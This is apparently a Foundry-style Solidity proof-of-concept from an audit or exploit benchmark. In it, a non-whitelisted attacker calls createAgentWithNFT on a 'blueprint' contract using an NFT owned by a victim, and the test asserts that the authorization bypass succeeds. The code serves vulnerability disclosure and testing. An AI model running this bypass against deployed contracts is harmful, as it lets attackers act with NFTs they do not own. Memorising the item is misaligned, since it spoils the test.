// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        address victim = address(0xB0B);

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);

        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");
        assertEq(nft.ownerOf(1), victim, "victim not owner");

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaNFTWithoutOwnership", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created"
        );
    }
}
